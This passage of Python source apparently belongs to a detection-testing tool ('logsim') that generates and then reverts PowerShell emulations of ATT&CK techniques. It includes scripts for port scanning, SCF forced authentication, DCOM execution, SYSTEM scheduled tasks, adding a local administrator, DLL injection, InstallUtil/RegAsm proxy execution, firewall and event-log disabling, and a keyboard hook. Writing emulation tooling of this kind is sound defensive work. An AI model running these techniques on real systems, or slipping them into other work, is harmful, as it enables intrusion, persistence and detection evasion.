        "  $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height\n"
        "  $g = [System.Drawing.Graphics]::FromImage($bmp)\n"
        "  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)\n"
        "  $bmp.Save($png, [System.Drawing.Imaging.ImageFormat]::Png)\n"
        "  $g.Dispose(); $bmp.Dispose()\n"
        "  $fi = Get-Item $png\n"
        "  $r.bytes = $fi.Length\n"
        "  $r.captured = ($fi.Length -gt 0)\n"
        "} catch { $r.captured = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.captured) { $r.result = ('screen captured to ' + $r.bytes + ' bytes') }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _port_scan_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'port_scan'; ports = @(445,3389,5985) }\n"
        "$open = @()\n"
        "$scanned = 0\n"
        "foreach ($h in 1..24) {\n"
        "  foreach ($p in 445,3389,5985) {\n"
        "    $t = '192.168.0.' + $h\n"
        "    $scanned++\n"
        "    $c = New-Object System.Net.Sockets.TcpClient\n"
        "    try {\n"
        "      $ar = $c.BeginConnect($t, $p, $null, $null)\n"
        "      if ($ar.AsyncWaitHandle.WaitOne(150)) { $c.EndConnect($ar); $open += ($t + ':' + $p) }\n"
        "    } catch {}\n"
        "    $c.Close()\n"
        "  }\n"
        "}\n"
        "$r.scanned = $scanned\n"
        "$r.open = $open\n"
        "$r.result = ('scanned ' + $scanned + ' host/port pairs; ' + $open.Count + ' open')\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _forced_auth_scf_execute(params):
    tag = params["tag"]
    scf = _p(tag, "forced.scf")
    body = (
        "[Shell]\r\nCommand=2\r\n"
        "IconFile=\\\\127.0.0.1\\share\\logsim.ico\r\n"
        "[Taskbar]\r\nCommand=ToggleDesktop\r\n"
    )
    return (
        _h() +
        "$scf = " + _q(scf) + "\n"
        "$r = [ordered]@{ technique = 'forced_auth_scf'; scf = $scf }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $scf) | Out-Null\n"
        "Set-Content -Path $scf -Value " + _q(body) + " -Encoding ASCII\n"
        "try { Add-Type -AssemblyName System.Drawing -ErrorAction Stop; "
        "[System.Drawing.Icon]::ExtractAssociatedIcon($scf) | Out-Null; $r.icon_loaded = $true } "
        "catch { $r.icon_loaded = $false; $r.exec_error = $_.Exception.Message }\n"
        "try { Start-Process -FilePath 'explorer.exe' -ArgumentList ('/select,' + $scf) -PassThru -ErrorAction SilentlyContinue | Out-Null } catch {}\n"
        "Start-Sleep -Seconds 3\n"
        "$r.result = 'SCF with a UNC icon target rendered (SMB auth attempt to 127.0.0.1)'\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _dcom_mmc20_execute(params):
    tag = params["tag"]
    marker = _p(tag, "dcom.marker")
    return (
        _h() +
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'dcom_mmc20' }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  $mmc = [Activator]::CreateInstance([type]::GetTypeFromProgID('MMC20.Application'))\n"
        "  $mmc.Document.ActiveView.ExecuteShellCommand('cmd.exe', $null, ('/c echo dcom-" + tag + ">' + $marker), '7')\n"
        "  $r.instantiated = $true\n"
        "} catch { $r.instantiated = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'MMC20.Application executed the shell command' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _portproxy_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'portproxy'; listen = '127.0.0.1:47099' }\n"
        "try {\n"
        "  & netsh.exe interface portproxy add v4tov4 listenport=47099 listenaddress=127.0.0.1 connectport=445 connectaddress=127.0.0.1 2>&1 | Out-Null\n"
        "  $r.added = ($LASTEXITCODE -eq 0)\n"
        "  $r.rules = (& netsh.exe interface portproxy show v4tov4 2>&1 | Out-String)\n"
        "} catch { $r.added = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & netsh.exe interface portproxy delete v4tov4 listenport=47099 listenaddress=127.0.0.1 2>&1 | Out-Null; $r.reverted = ($LASTEXITCODE -eq 0) } catch {}\n"
        "if ($r.added) { $r.result = 'portproxy rule added then removed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


_WALL_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimWall {
  [DllImport("user32.dll", CharSet=CharSet.Auto)]
  public static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);
  public static void Set(string p) { SystemParametersInfo(20, 0, p, 3); }
}
"""


def _wallpaper_deface_execute(params):
    tag = params["tag"]
    bmp = _p(tag, "deface.bmp")
    return (
        _h() +
        "$bmp = " + _q(bmp) + "\n"
        "$r = [ordered]@{ technique = 'wallpaper_deface'; bmp = $bmp }\n"
        "try {\n"
        "  Add-Type -AssemblyName System.Drawing -ErrorAction Stop\n"
        "  Add-Type -TypeDefinition " + _q(_WALL_CS) + " -ErrorAction Stop\n"
        "  $img = New-Object System.Drawing.Bitmap 800, 600\n"
        "  $g = [System.Drawing.Graphics]::FromImage($img)\n"
        "  $g.Clear([System.Drawing.Color]::DarkRed)\n"
        "  $font = New-Object System.Drawing.Font 'Arial', 28, ([System.Drawing.FontStyle]::Bold)\n"
        "  $g.DrawString('LOGSIM DEFACEMENT ' + " + _q(tag) + ", $font, [System.Drawing.Brushes]::White, 40, 260)\n"
        "  $g.Dispose()\n"
        "  $img.Save($bmp, [System.Drawing.Imaging.ImageFormat]::Bmp)\n"
        "  $img.Dispose()\n"
        "  $r.previous = (Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -ErrorAction SilentlyContinue).WallPaper\n"
        "  $r.previous_style = (Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -ErrorAction SilentlyContinue).WallpaperStyle\n"
        "  Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -Value $bmp\n"
        "  Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -Value '0'\n"
        "  [LogSimWall]::Set($bmp)\n"
        "  $r.changed = $true\n"
        "} catch { $r.changed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 3\n"
        "try {\n"
        "  if ($r.previous) { Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -Value $r.previous; [LogSimWall]::Set($r.previous) }\n"
        "  else { Remove-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -ErrorAction SilentlyContinue; [LogSimWall]::Set('') }\n"
        "  if ($null -ne $r.previous_style) { Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -Value $r.previous_style }\n"
        "  $r.reverted = $true\n"
        "} catch { $r.reverted = $false }\n"
        "if ($r.changed) { $r.result = 'wallpaper changed then restored' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Cleanup
# ══════════════════════════════════════════════════════════════════════════════

def _cmstp_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "cmstp.inf"),
                                  _p(p["tag"], "cmstp.marker")])(params)


def _rundll32_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "rundll32.marker")])(params)


def _wmic_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "wmic.xsl"),
                                  _p(p["tag"], "wmic.marker")])(params)


def _certutil_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "decode.b64"),
                                  _p(p["tag"], "decoded.bat"),
                                  _p(p["tag"], "certutil.marker")])(params)


def _csc_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "compile.cs"),
                                  _p(p["tag"], "compiled.exe"),
                                  _p(p["tag"], "compiled.pdb"),
                                  _p(p["tag"], "csc.marker")])(params)


def _cscript_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "script.vbs"),
                                  _p(p["tag"], "cscript.marker")])(params)


def _inject_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "notepad.pid")])(params)


def _keyboard_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "keyboard.log")])(params)


def _ifeo_remove_cleanup(image: str) -> str:
    """Remove only the Debugger value we set, then the key only if that left it
    empty -- an existing IFEO key for the image belongs to the box, not to us."""
    return (
        "$key = " + _q(_ifeo_key(image)) + "\n"
        "if (Test-Path $key) {\n"
        "  Remove-ItemProperty -Path $key -Name Debugger -ErrorAction SilentlyContinue\n"
        "  $names = @((Get-Item $key).GetValueNames())\n"
        "  $subs = @(Get-ChildItem $key -ErrorAction SilentlyContinue)\n"
        "  if ($names.Count -eq 0 -and $subs.Count -eq 0) { Remove-Item -Path $key -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _ifeo_cleanup(params):
    return _ifeo_remove_cleanup("notepad.exe")


def _sethc_cleanup(params):
    return _ifeo_remove_cleanup("sethc.exe")


def _active_setup_cleanup(params):
    return _reg_cleanup(lambda p: [
        "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Active Setup\\"
        f"Installed Components\\{_guid(p['tag'], 'activesetup')}"])(params)


def _com_cleanup(params):
    tag = params["tag"]
    key = "HKCU:\\Software\\Classes\\CLSID\\" + _guid(tag, "com")
    files = ",".join(_q(f) for f in (_p(tag, "hijack.sct"),
                                     _p(tag, "comhijack.marker")))
    return (
        "$key = " + _q(key) + "\n"
        "if (Test-Path $key) { Remove-Item -Path $key -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _acl_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "acl")])(params)


def _timestomp_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "timestomp.txt")])(params)


def _ads_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "ads-carrier.txt")])(params)


def _motw_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "motw.txt")])(params)


def _screen_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "screen.png")])(params)


def _scf_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "forced.scf")])(params)


def _dcom_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "dcom.marker")])(params)


def _portproxy_cleanup(params):
    return ("try { & netsh.exe interface portproxy delete v4tov4 listenport=47099 "
            "listenaddress=127.0.0.1 2>&1 | Out-Null } catch {}\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n")


def _wallpaper_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "deface.bmp")])(params)


def _noop_cleanup(params):
    return "@{ removed = $true } | ConvertTo-Json -Compress\n"


ACTIVITY_PAYLOADS = {
    # Execution / proxy execution
    "cmstp_inf": {
        "description": "cmstp.exe silent INF install whose RunPreSetupCommands spawns a child (T1218.003)",
        "execute": _cmstp_inf_execute, "cleanup": _cmstp_cleanup,
        "judge": _judge("cmstp INF"), "needs": ("tag",)},
    "rundll32_shellexec": {
        "description": "rundll32 shell32.dll,ShellExec_RunDLL proxy-executes a child (T1218.011)",
        "execute": _rundll32_shellexec_execute, "cleanup": _rundll32_cleanup,
        "judge": _judge("rundll32 ShellExec"), "needs": ("tag",)},
    "wmic_xsl": {
        "description": "wmic /format: loads a local XSL whose JScript runs a child (T1220)",
        "execute": _wmic_xsl_execute, "cleanup": _wmic_cleanup,
        "judge": _judge("wmic XSL"), "needs": ("tag",)},
    "certutil_decode": {
        "description": "certutil -decode a base64 script, then run it (T1140)",
        "execute": _certutil_decode_execute, "cleanup": _certutil_cleanup,
        "judge": _judge("certutil decode"), "needs": ("tag",)},
    "csc_compile": {
        "description": "csc.exe compiles a C# marker program at runtime, then runs it (T1027.004)",
        "execute": _csc_compile_execute, "cleanup": _csc_cleanup,
        "judge": _judge("csc compile"), "needs": ("tag",)},
    "cscript_vbs": {
        "description": "cscript //nologo runs a VBScript that spawns a child (T1059.005)",
        "execute": _cscript_vbs_execute, "cleanup": _cscript_cleanup,
        "judge": _judge("cscript VBScript"), "needs": ("tag",)},

    # Credential access
    "remote_thread_inject": {
        "description": "OpenProcess + VirtualAllocEx + WriteProcessMemory + CreateRemoteThread into notepad (T1055)",
        "execute": _remote_thread_inject_execute, "cleanup": _inject_cleanup,
        "judge": _judge("remote-thread injection"), "needs": ("tag",)},
    "cred_store_enum": {
        "description": "cmdkey /list and vaultcmd /listcreds enumeration of Windows Credentials (T1555.004)",
        "execute": _cred_store_enum_execute, "cleanup": _noop_cleanup,
        "judge": _judge("credential-store enumeration"), "needs": ()},
    "keyboard_hook": {
        "description": "SetWindowsHookEx WH_KEYBOARD_LL installed for 15 s, then unhooked (T1056.001)",
        "execute": _keyboard_hook_execute, "cleanup": _keyboard_cleanup,
        "judge": _judge("keyboard hook"), "needs": ("tag",)},

    # Persistence
    "ifeo_debugger": {
        "description": "IFEO Debugger on notepad.exe, then launch notepad; key removed in cleanup (T1546.012)",
        "execute": _ifeo_debugger_execute, "cleanup": _ifeo_cleanup,
        "judge": _judge("IFEO debugger"), "needs": ("tag",)},
    "accessibility_backdoor": {
        "description": "IFEO Debugger on sethc.exe (accessibility backdoor); key removed in cleanup (T1546.008)",
        "execute": _accessibility_backdoor_execute, "cleanup": _sethc_cleanup,
        "judge": _judge("accessibility backdoor"), "needs": ("tag",)},
    "active_setup": {
        "description": "Active Setup StubPath under Installed Components; key removed in cleanup (T1547.014)",
        "execute": _active_setup_execute, "cleanup": _active_setup_cleanup,
        "judge": _judge("Active Setup"), "needs": ("tag",)},
    "com_hijack": {
        "description": "HKCU CLSID InprocServer32 -> scrobj.dll with a scriptlet, then instantiate (T1546.015)",
        "execute": _com_hijack_execute, "cleanup": _com_cleanup,
        "judge": _judge("COM hijack"), "needs": ("tag",)},

    # Defense evasion
    "firewall_disable": {
        "description": "netsh advfirewall all profiles off, then back on (T1562.004, reverted)",
        "execute": _firewall_disable_execute, "cleanup": _noop_cleanup,
        "judge": _judge("firewall disable"), "needs": ()},
    "event_channel_disable": {
        "description": "wevtutil sl Microsoft-Windows-PowerShell/Operational /e:false, then :true (T1562.002)",
        "execute": _event_channel_disable_execute, "cleanup": _noop_cleanup,
        "judge": _judge("event-channel disable"), "needs": ()},
    "acl_everyone_full": {
        "description": "icacls grants Everyone:(OI)(CI)F on a scratch dir, then removes it (T1222.001)",
        "execute": _acl_everyone_full_execute, "cleanup": _acl_cleanup,
        "judge": _judge("Everyone:F ACL"), "needs": ("tag",)},
    "timestomp": {
        "description": "Backdate a dropped file's creation/write/access times to 2019 (T1070.006)",
        "execute": _timestomp_execute, "cleanup": _timestomp_cleanup,
        "judge": _judge("timestomp"), "needs": ("tag",)},
    "ads_hidden": {
        "description": "Write a hidden alternate data stream on a carrier file (T1564.004)",
        "execute": _ads_hidden_execute, "cleanup": _ads_cleanup,
        "judge": _judge("alternate data stream"), "needs": ("tag",)},
    "motw_remove": {
        "description": "Write a Zone.Identifier mark-of-the-web, then clear it with Unblock-File (T1553.005)",
        "execute": _motw_remove_execute, "cleanup": _motw_cleanup,
        "judge": _judge("mark-of-the-web removal"), "needs": ("tag",)},

    # Collection / discovery / impact
    "screen_capture": {
        "description": "GDI CopyFromScreen to a PNG, deleted in cleanup (T1113)",
        "execute": _screen_capture_execute, "cleanup": _screen_cleanup,
        "judge": _judge("screen capture"), "needs": ("tag",)},
    "port_scan": {
        "description": "TcpClient connect scan of 24 LAN hosts on 445/3389/5985 (T1046)",
        "execute": _port_scan_execute, "cleanup": _noop_cleanup,
        "judge": _judge("port scan"), "needs": ()},
    "forced_auth_scf": {
        "description": "Drop an SCF whose icon points at \\\\127.0.0.1, then render it (T1187)",
        "execute": _forced_auth_scf_execute, "cleanup": _scf_cleanup,
        "judge": _judge("forced authentication (.scf)"), "needs": ("tag",)},
    "dcom_mmc20": {
        "description": "Instantiate MMC20.Application and ExecuteShellCommand a child (T1021.003)",
        "execute": _dcom_mmc20_execute, "cleanup": _dcom_cleanup,
        "judge": _judge("DCOM MMC20.Application"), "needs": ("tag",)},
    "portproxy": {
        "description": "netsh interface portproxy v4tov4 rule added, then deleted (T1090.001)",
        "execute": _portproxy_execute, "cleanup": _portproxy_cleanup,
        "judge": _judge("portproxy"), "needs": ()},
    "wallpaper_deface": {
        "description": "Draw a defacement BMP, set it as wallpaper, then restore (T1491.001)",
        "execute": _wallpaper_deface_execute, "cleanup": _wallpaper_cleanup,
        "judge": _judge("wallpaper defacement"), "needs": ("tag",)},
}


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 2 -- detection-class coverage (no staged tools)
#
# These close the gaps the first live run exposed: the tenant alerts on scheduled
# tasks, privileged-group changes, file reputation, BITS and signed-binary proxy
# execution, and none of the original 25 payloads reached those detectors. Everything
# here uses only Windows binaries; the only staged-tool dependency is tranche 3.
# ══════════════════════════════════════════════════════════════════════════════

def _wmic_process_create_execute(params):
    tag = params["tag"]
    bat, marker = _p(tag, "wmicproc.cmd"), _p(tag, "wmicproc.marker")
    return (
        _h() +
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'wmic_process_create'; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho wmicproc-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        # wmic.exe lives under System32\wbem, not System32 -- a bare Test-Path missed it.
        "$wmic = 'C:\\Windows\\System32\\wbem\\wmic.exe'\n"
        "if (-not (Test-Path $wmic)) { $wmic = 'wmic.exe' }\n"
        "$r.wmic = $wmic\n"
        # Win32_Process.Create needs an executable, not a .cmd -- wrap it in cmd.exe.
        # The whole command line must be ONE argument: a bare `/c` token is read by
        # wmic as an (invalid) verb switch.
        "$line = 'cmd.exe /c ' + $bat\n"
        "try { & $wmic process call create $line 2>&1 | Out-Null; "
        "$r.rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'WMIC Win32_Process.Create ran the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _wmic_process_create_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "wmicproc.cmd"),
                                  _p(p["tag"], "wmicproc.marker")])(params)


def _task_name(tag: str) -> str:
    return f"logsim-{tag}"


def _schtasks_persist_execute(params):
    tag = params["tag"]
    name = _task_name(tag)
    bat, marker = _p(tag, "task.cmd"), _p(tag, "schtasks.marker")
    return (
        _h() +
        "$name = " + _q(name) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'schtasks_persist'; task = $name; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho schtasks-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "& schtasks.exe /delete /tn $name /f 2>&1 | Out-Null\n"
        "try {\n"
        "  & schtasks.exe /create /tn $name /tr $bat /sc onlogon /ru SYSTEM /rl HIGHEST /f 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) {\n"
        "  & schtasks.exe /run /tn $name 2>&1 | Out-Null\n"
        "  $r.ran = ($LASTEXITCODE -eq 0)\n"
        "}\n"
        "Start-Sleep -Seconds 6\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.created) { $r.result = 'scheduled task registered (onlogon, SYSTEM) and run' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _schtasks_persist_cleanup(params):
    tag = params["tag"]
    name = _task_name(tag)
    files = ",".join(_q(f) for f in (_p(tag, "task.cmd"), _p(tag, "schtasks.marker")))
    return (
        "& schtasks.exe /delete /tn " + _q(name) + " /f 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = -not [bool](& schtasks.exe /query /tn " + _q(name) + " 2>&1 | Select-String 'logsim-') } "
        "| ConvertTo-Json -Compress\n"
    )


def _account_name(tag: str) -> str:
    return f"logsim{tag}"


def _local_account_add_execute(params):
    tag = params["tag"]
    user = _account_name(tag)
    pw = f"Lg!s{tag}9Q"
    return (
        _h() +
        "$user = " + _q(user) + "\n"
        "$pw = " + _q(pw) + "\n"
        "$r = [ordered]@{ technique = 'local_account_add'; user = $user }\n"
        "& net.exe user $user /delete 2>&1 | Out-Null\n"
        "try {\n"
        "  & net.exe user $user $pw /add 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) {\n"
        "  & net.exe localgroup administrators $user /add 2>&1 | Out-Null\n"
        "  $r.admin_added = ($LASTEXITCODE -eq 0)\n"
        "}\n"
        "if ($r.created) { $r.result = 'local user created and added to Administrators' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _local_account_add_cleanup(params):
    user = _account_name(params["tag"])
    return (
        "$user = " + _q(user) + "\n"
        "& net.exe localgroup administrators $user /delete 2>&1 | Out-Null\n"
        "& net.exe user $user /delete 2>&1 | Out-Null\n"
        "& net.exe user $user 2>&1 | Out-Null\n"
        "@{ removed = ($LASTEXITCODE -ne 0) } | ConvertTo-Json -Compress\n"
    )


def _mavinject_inject_execute(params):
    tag = params["tag"]
    pidfile = _p(tag, "mavinject.pid")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'mavinject_inject' }\n"
        "$mv = 'C:\\Windows\\System32\\mavinject.exe'\n"
        "$dll = 'C:\\Windows\\System32\\version.dll'\n"
        "$r.mavinject_present = Test-Path $mv\n"
        "if (-not $r.mavinject_present) { $r.exec_error = 'mavinject.exe not present'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "try {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  Set-Content -Path " + _q(pidfile) + " -Value $np.Id -Encoding ASCII\n"
        "  Start-Sleep -Seconds 2\n"
        "  $r.target_pid = $np.Id\n"
        "  & $mv ([string]$np.Id) /INJECTRUNNING $dll 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE\n"
        "  $r.injected = ($r.rc -eq 0)\n"
        "  $r.process_alive = -not $np.HasExited\n"
        "  try { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "} catch { $r.injected = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.injected) { $r.result = 'Mavinject injected version.dll into notepad' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _mavinject_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "mavinject.pid")])(params)


_INSTALLUTIL_CS = """
using System;
using System.Collections;
using System.ComponentModel;
using System.Configuration.Install;
[RunInstaller(true)]
public class LogSimInstaller : Installer {
  public override void Install(IDictionary state) {
    System.IO.File.WriteAllText(@"__MARKER__", "installutil-__TAG__");
    base.Install(state);
  }
  public override void Uninstall(IDictionary state) { base.Uninstall(state); }
}
"""


def _installutil_proxy_execute(params):
    tag = params["tag"]
    src, dll, marker = (_p(tag, "installutil.cs"), _p(tag, "installutil.dll"),
                        _p(tag, "installutil.marker"))
    source = _INSTALLUTIL_CS.replace("__MARKER__", marker).replace("__TAG__", tag)
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dll = " + _q(dll) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'installutil_proxy'; source = $src; dll = $dll }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'csc.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$csc = Join-Path $fw 'csc.exe'\n"
        "$iu = Join-Path $fw 'InstallUtil.exe'\n"
        "$r.compiler = $csc\n"
        "if ((Test-Path $csc) -and (Test-Path $iu)) {\n"
        "  try {\n"
        "    $sci = Join-Path $fw 'System.Configuration.Install.dll'\n"
        # A RunInstaller class is a library: /target:exe needs a Main and fails CS5001.
        "    $cout = & $csc /nologo /target:library ('/out:' + $dll) ('/r:' + $sci) $src 2>&1 | Out-String\n"
        "    $r.compiled = ((Test-Path $dll) -and ($LASTEXITCODE -eq 0))\n"
        "    if (-not $r.compiled) { $r.compile_error = ($cout -replace \"`r?`n\", ' ').Trim() }\n"
        "  } catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.compiled) {\n"
        "    try { & $iu /logfile= /LogToConsole=false $dll 2>&1 | Out-Null; "
        "$r.installutil_rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "  }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe/InstallUtil.exe not found under .NET Framework v4' }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'InstallUtil ran the assembly Install method' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _installutil_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "installutil.cs"),
                                  _p(p["tag"], "installutil.dll"),
                                  _p(p["tag"], "installutil.pdb"),
                                  # InstallUtil writes <assembly>.InstallState next to the DLL.
                                  _p(p["tag"], "installutil.InstallState"),
                                  _p(p["tag"], "installutil.marker")])(params)


_REGASM_CS = """
using System;
using System.Runtime.InteropServices;
[ComVisible(true)]
[Guid("__GUID__")]
[ProgId("LogSim.__TAG__")]
[ClassInterface(ClassInterfaceType.None)]
public class LogSimCom {
  [ComRegisterFunction]
  public static void Register(Type t) {
    System.IO.File.WriteAllText(@"__MARKER__", "regasm-__TAG__");
  }
  [ComUnregisterFunction]
  public static void Unregister(Type t) { }
}
"""


def _regasm_proxy_execute(params):
    tag = params["tag"]
    guid = _guid(tag, "regasm")
    src, dll, marker = (_p(tag, "regasm.cs"), _p(tag, "regasm.dll"),
                        _p(tag, "regasm.marker"))
    source = (_REGASM_CS.replace("__MARKER__", marker).replace("__TAG__", tag)
              # [Guid] takes the brace-less "D" form; csc rejects {…} with CS0647.
              .replace("__GUID__", guid.strip("{}")))
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dll = " + _q(dll) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$guid = " + _q(guid) + "\n"
        "$r = [ordered]@{ technique = 'regasm_proxy'; source = $src; dll = $dll; clsid = $guid }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'csc.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$csc = Join-Path $fw 'csc.exe'\n"
        "$regasm = Join-Path $fw 'RegAsm.exe'\n"
        "$r.tool = $regasm\n"
        "if ((Test-Path $csc) -and (Test-Path $regasm)) {\n"
        "  try {\n"
        "    & $csc /nologo /target:library ('/out:' + $dll) $src 2>&1 | Out-Null\n"
        "    $r.compiled = ((Test-Path $dll) -and ($LASTEXITCODE -eq 0))\n"
        "  } catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.compiled) {\n"
        "    try { & $regasm /nologo $dll 2>&1 | Out-Null; "
        "$r.regasm_rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "  }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe/RegAsm.exe not found under .NET Framework v4' }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'RegAsm invoked the ComRegisterFunction' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _regasm_cleanup(params):
    tag = params["tag"]
    guid = _guid(tag, "regasm")
    keys = [("Registry::HKEY_CLASSES_ROOT\\CLSID\\" + guid),
            ("Registry::HKEY_CLASSES_ROOT\\LogSim." + tag)]
    files = [_p(tag, "regasm.cs"), _p(tag, "regasm.dll"), _p(tag, "regasm.marker")]
